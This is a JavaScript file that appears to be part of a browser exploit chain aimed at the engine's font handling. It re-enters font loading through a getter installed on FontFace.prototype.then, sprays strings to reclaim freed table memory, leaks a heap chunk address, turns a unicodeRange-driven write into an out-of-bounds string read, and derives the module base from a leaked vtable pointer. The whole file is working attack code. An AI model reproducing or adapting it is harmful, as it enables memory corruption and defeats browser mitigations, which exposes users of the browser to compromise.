//#region Constants
const state = { leak: null, oob: null };

let savedThenDescriptor = null;
let thenGetterCount = 0;
let writeFamilyCounter = 0;
//#endregion
//#region State
function dropStringRefs() {
  if (state.leak) state.leak.str = null;
  state.oob = null;
}
//#endregion
//#region Trigger
function thenGetterCalls() {
  return thenGetterCount;
}

function installThenGetter(handler) {
  savedThenDescriptor = Object.getOwnPropertyDescriptor(FontFace.prototype, 'then') || null;
  let depth = 0;
  Object.defineProperty(FontFace.prototype, 'then', {
    configurable: true,
    get() {
      if (depth === 0) {
        depth = 1;
        thenGetterCount += 1;
        try {
          handler();
        } finally {
          depth = 0;
        }
      }
      return undefined;
    },
  });
}

function restoreThenGetter() {
  if (savedThenDescriptor) Object.defineProperty(FontFace.prototype, 'then', savedThenDescriptor);
  else delete FontFace.prototype.then;
  savedThenDescriptor = null;
}

function addFamily(family, unicodeRange) {
  const desc = {};
  if (unicodeRange) desc.unicodeRange = unicodeRange;
  const face = new FontFace(family, 'local(Helvetica)', desc);
  face.loaded;
  document.fonts.add(face);
}

function canvasContext() {
  const canvas = typeof OffscreenCanvas !== 'undefined'
    ? new OffscreenCanvas(10, 10)
    : Object.assign(document.createElement('canvas'), { width: 10, height: 10 });
  return canvas.getContext('2d');
}

function measure(family, sizePx, text = 'a') {
  const ctx = canvasContext();
  ctx.font = `${sizePx}px ${family}`;
  ctx.measureText(text);
}
//#endregion
//#region Table
function bytesToFlatString(bytes) {
  let s = '';
  for (let i = 0; i < bytes.length; i += 1) s += String.fromCharCode(bytes[i]);
  s.charCodeAt(bytes.length - 1);
  return s;
}

function buildTableBytes(spec) {
  const LAYOUT = activeLayout();
  const a = new Uint8Array(LAYOUT.stringLen);
  for (let i = 0; i < LAYOUT.bucketCount; i += 1) {
    const o = LAYOUT.valueCharOffset + LAYOUT.bucketStride * i;
    writeU64(a, o, spec.buffer || 0n);
    writeU32(a, o + 8, spec.cap || 0);
    writeU32(a, o + 12, spec.size || 0);
  }
  return a;
}

function bucketState(str, bucketIndex) {
  const LAYOUT = activeLayout();
  const o = LAYOUT.valueCharOffset + LAYOUT.bucketStride * bucketIndex;
  const b = [];
  for (let k = 0; k < 16; k += 1) b.push(str.charCodeAt(o + k) & 0xff);
  const inline = [];
  for (let k = 0; k < 16; k += 1) inline.push(str.charCodeAt(o + 16 + k) & 0xff);
  const buf = readU64(b, 0);
  const cap = readU32(b, 8);
  const size = readU32(b, 12);
  return {
    buffer: buf,
    cap,
    size,
    inlineFrom: readU32(inline, 0),
    inlineTo: readU32(inline, 4),
    inlinePtr: readU64(inline, 8),
  };
}

function detectLeak(str) {
  const LAYOUT = activeLayout();
  for (let i = 0; i < LAYOUT.bucketCount; i += 1) {
    const st = bucketState(str, i);
    const validTo = st.inlineTo === 0x7fffffff || st.inlineTo === LAYOUT.unicodeRangeMax;
    if (st.size === 1 && st.cap === 1 && st.buffer !== 0n && validTo) {
      const chunk = st.buffer - BigInt(LAYOUT.bucketSize) - BigInt(LAYOUT.bucketSize * i);
      return { chunk };
    }
  }
  return null;
}
//#endregion
//#region Leak
function runLeakRound(config) {
  const LAYOUT = activeLayout();
  const nKeys = config.keysInGetter;
  const sprayN = config.spray;
  const family = 'galberik_2_0_fake_font_leak';
  const bytes = buildTableBytes({ buffer: 0, cap: 0, size: 0 });
  const spray = [];
  addFamily(family, null);
  let triggered = false;

  installThenGetter(() => {
    if (triggered) return;
    triggered = true;
    for (let k = 0; k < nKeys; k += 1) {
      try {
        measure(family + ', sans-serif', 30 + k);
      } catch {}
    }
    for (let k = 0; k < sprayN; k += 1) {
      try {
        spray.push(bytesToFlatString(bytes));
      } catch {}
    }
  });

  try {
    measure(family, 10);
  } finally {
    restoreThenGetter();
  }

  let hit = null;
  let hitIndex = -1;
  for (let i = 0; i < spray.length; i += 1) {
    const d = detectLeak(spray[i]);
    if (d) {
      hit = d;
      hitIndex = i;
      break;
    }
  }
  let diag = null;
  if (!hit) {
    const samples = [];
    let changed = 0;
    for (let i = 0; i < spray.length; i += 1) {
      const s = spray[i];
      let diffs = [];
      for (let j = 0; j < LAYOUT.stringLen; j += 1) {
        const c = s.charCodeAt(j) & 0xff;
        if (c !== bytes[j]) {
          if (diffs.length < 12) diffs.push([j, c, bytes[j]]);
          else diffs.push([j]);
        }
      }
      if (diffs.length) {
        changed += 1;
        if (samples.length < 3) {
          const states = [];
          for (let b = 0; b < LAYOUT.bucketCount; b += 1) {
            const st = bucketState(s, b);
            states.push([st.size, st.cap, toHex(st.buffer), st.inlineFrom, st.inlineTo, toHex(st.inlinePtr)]);
          }
          samples.push({ i, len: s.length, diffs: diffs.slice(0, 12), diffCount: diffs.length, states });
        }
      }
    }
    diag = { getterCalls: thenGetterCalls(), nKeys, sprayLen: spray.length, changed, samples };
  }
  return { ok: !!hit, spray, hit, hitIndex, diag };
}

function runStageLeak(config) {
  const r = runLeakRound(config);
  if (!r.ok) fail('Unable to reclaim leak chunk', r.diag);
  config.chunk = r.hit.chunk;
  state.leak = {
    chunk: r.hit.chunk,
    str: r.spray[r.hitIndex],
  };
}
//#endregion
//#region Write
function runWriteRound(target, from, to, config) {
  const LAYOUT = activeLayout();
  const nKeys = config.keysInGetter;
  const sprayN = config.spray;
  if (!(from >= 0 && to >= from && to <= LAYOUT.unicodeRangeMax)) fail('Invalid unicode range', { from, to });
  const range = `U+${from.toString(16).toUpperCase()}-${to.toString(16).toUpperCase()}`;
  const family = `galberik_2_0_fake_font_write_${writeFamilyCounter += 1}`;
  const bytes = buildTableBytes({ buffer: BigInt(target), cap: 1, size: 0 });
  const spray = [];
  addFamily(family, range);
  let triggered = false;

  installThenGetter(() => {
    if (triggered) return;
    triggered = true;
    for (let k = 0; k < nKeys; k += 1) {
      try {
        measure(family + ', sans-serif', 30 + k);
      } catch {}
    }
    for (let k = 0; k < sprayN; k += 1) {
      try {
        spray.push(bytesToFlatString(bytes));
      } catch {}
    }
  });

  try {
    measure(family, 10);
  } finally {
    restoreThenGetter();
  }

  const targetBig = BigInt(target);
  let reclaimed = false;
  const diagChanged = [];
  for (let i = 0; i < spray.length; i += 1) {
    for (let b = 0; b < LAYOUT.bucketCount; b += 1) {
      const st = bucketState(spray[i], b);
      if (st.size === 1 && st.cap === 1 && st.buffer === targetBig) {
        reclaimed = true;
        break;
      }
      if (st.size !== 0 || st.cap !== 1 || st.buffer !== targetBig) {
        diagChanged.push([i, b, st.size, st.cap, toHex(st.buffer)]);
      }
    }
    if (reclaimed) break;
  }
  let diag = null;
  if (!reclaimed) {
    diag = {
      getterCalls: thenGetterCalls(),
      nKeys,
      sprayLen: spray.length,
      changed: diagChanged.length,
      samples: diagChanged.slice(0, 12),
    };
  }
  return { ok: reclaimed, diag };
}

function stageWrite16(target, from, to, config) {
  const r = runWriteRound(target, from, to, config);
  if (!r.ok) fail('Unable to reclaim write target', r.diag);
}
//#endregion
//#region OOB
function stageOob(config) {
  const LAYOUT = activeLayout();
  if (!state.leak) fail('Leak chunk is not available');
  const chars = state.leak.chunk + BigInt(LAYOUT.dataDelta);
  stageWrite16(chars, 2, LAYOUT.unicodeRangeMax, config);
  const str = state.leak.str;
  let ptr = 0n;
  for (let i = 7; i >= 0; i -= 1) ptr = (ptr << 8n) | BigInt(str.charCodeAt(8 + i) & 0xff);
  if (ptr === 0n && str.length >= 16) fail('Unable to derive OOB base');
  stageWrite16(state.leak.chunk, 2, LAYOUT.unicodeRangeMax, config);
  const base = ptr === 0n ? null : ptr;
  state.oob = { str: state.leak.str, base };
  config.oobBase = base;
}

function oobByte(off) {
  if (!state.oob) fail('OOB state is not available');
  return state.oob.str.charCodeAt(off) & 0xff;
}

function oobU64(off) {
  let x = 0n;
  for (let i = 7; i >= 0; i -= 1) x = (x << 8n) | BigInt(oobByte(off + i));
  return x;
}

function leakModuleBase(config) {
  const OFFSETS = activeOffsets();
  if (!state.oob) fail('OOB state is not available');
  const v = oobU64(0);
  const vtable = BigInt(OFFSETS.vtable_css_font_accessor);
  if ((v & 0xfffn) !== (vtable & 0xfffn)) fail('Unexpected vtable shape: ' + toHex(v));
  const base = v - vtable;
  if ((base & 0xfffn) !== 0n) fail('Module base is not aligned: ' + toHex(base));
  config.moduleBase = base;
}
//#endregion
